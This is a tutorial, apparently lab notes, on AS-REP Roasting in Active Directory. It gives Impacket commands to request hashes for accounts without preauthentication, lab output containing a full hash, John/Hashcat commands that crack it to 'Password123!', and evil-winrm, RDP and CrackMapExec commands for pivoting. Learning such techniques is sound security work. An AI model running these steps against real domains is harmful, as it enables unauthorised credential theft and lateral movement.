# AS-REP Roasting

## 📖 Concept
AS-REP (Authentication Service Response) Roasting is a Kerberos attack that targets user accounts configured with the "Do not require Kerberos preauthentication" setting. 

Normally, when a user requests a Ticket Granting Ticket (TGT), they must prove their identity via preauthentication (using their password hash to encrypt a timestamp). If preauthentication is disabled, the Domain Controller returns the TGT (encrypted with the user's hash) to *anyone* who asks for it. An attacker can request this ticket and crack the hash offline to recover the plaintext password.

## 🎯 Prerequisites
- A Domain Controller (DC) with an account that has preauthentication disabled.
- Network access to the DC (TCP/UDP 88 - Kerberos).
- Impacket suite installed on the attacker machine.
- A cracking tool (Hashcat or John the Ripper).

---

## 🛠️ Step-by-Step Execution

### 1. Identify Vulnerable Accounts (Blind)
If you have valid credentials, you can enumerate the domain to find vulnerable users using Impacket:
```bash
GetNPUsers.py 'DOMAIN.LOCAL/Username:Password' -dc-ip <DC_IP> -request
```
(If you don't have credentials, you can check this manually in ADUC, or use tools like Windapsearch or BloodHound if you have a foothold).

2. Extract the Hash (Unauthenticated)
If you have a list of users, you can attempt to roast all of them without any valid credentials.
Create a file with usernames (one per line) and run:

```bash
GetNPUsers.py 'DOMAIN.LOCAL/' -dc-ip <DC_IP> -usersfile users.txt -no-pass -request -outputfile asrep_hash.txt -format john
```
(Note: The trailing slash in 'DOMAIN.LOCAL/' and the positional argument structure are mandatory).

**expected:**
```bash
naxy@kali ~ [192.168.56.104]# /usr/share/doc/python3-impacket/examples/GetNPUsers.py 'AD-LAB.local/' -dc-ip 192.168.56.10 -usersfile filewithbaduser.txt -no-pass -request -outputfile john_bad_user_hash.txt -format john
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

$krb5asrep$baduser@AD-LAB.LOCAL:ccf8671fbb98ab6e0fc84671961015d9$b0252905e0f4a2699837c952f9ced521dd5e4e12bd0eddb29bd7f00899fd7e07f3dd7fe1d22659a120e195941b319f6dfcd74d9d51a3a3784097c72140f0020ead9afd536c45240f8cf0c058327f53961d1fa15fb0d0f9177441d134705641164b80e0f99ff5a008592538dbe7e78c4a1c309a3c6147d76537476deec9d9679f11c6507b4c831d908c8694d1382f74ddf0e217c9679bbd11d5bdca63c81e90484cbdc020e23c5a57e724ae6ae6c54520e94be60fe46751d466f55907a78676e33a66c3edeef24f7897fe08b76c1e78aaf25cb9c9e6af473f018bf4cccf826d02d8d5a6e0778111a1e3c5fdbb
naxy@kali ~ [192.168.56.104]#
```

3. Crack the Hash
The output hash begins with $krb5asrep$23$. Move it to your cracking rig.
Using John the Ripper:

```bash
john --format=krb5asrep --wordlist=/usr/share/wordlists/rockyou.txt asrep_hash.txt
Using Hashcat (Mode 18200):
```

```bash
hashcat -m 18200 asrep_hash.txt /usr/share/wordlists/rockyou.txt
```
**expected:**
```bash
naxy@kali ~ [192.168.56.104]# john --format=krb5asrep --wordlist=/tmp/my_custom_wordlist.txt john_bad_user_hash.txt
Using default input encoding: UTF-8
Loaded 1 password hash (krb5asrep, Kerberos 5 AS-REP etype 17/18/23 [MD4 HMAC-MD5 RC4 / PBKDF2 HMAC-SHA1 AES 256/256 AVX2 8x])
Will run 2 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
Warning: Only 1 candidate left, minimum 16 needed for performance.
Password123!     ($krb5asrep$baduser@AD-LAB.LOCAL)     
1g 0:00:00:00 DONE (2026-12-08 19:19) 50.00g/s 50.00p/s 50.00c/s 50.00C/s Password123!
Use the "--show" option to display all of the cracked passwords reliably
Session completed. 
naxy@kali ~ [192.168.56.104]# john --show john_bad_user_hash.txt
$krb5asrep$baduser@AD-LAB.LOCAL:Password123!

1 password hash cracked, 0 left
naxy@kali ~ [192.168.56.104]#  
```
4. Verify and Pivot
Once cracked, use the plaintext password to authenticate:
```bash
SMB/WinRM: evil-winrm -i <TARGET_IP> -u <USER> -p '<PASSWORD>'

RDP: xfreerdp /u:<USER> /d:DOMAIN.LOCAL /p:'<PASSWORD>' /v:<TARGET_IP> /cert:ignore

CrackMapExec: crackmapexec smb <TARGET_IP> -u <USER> -p '<PASSWORD>' -d DOMAIN.LOCAL
```
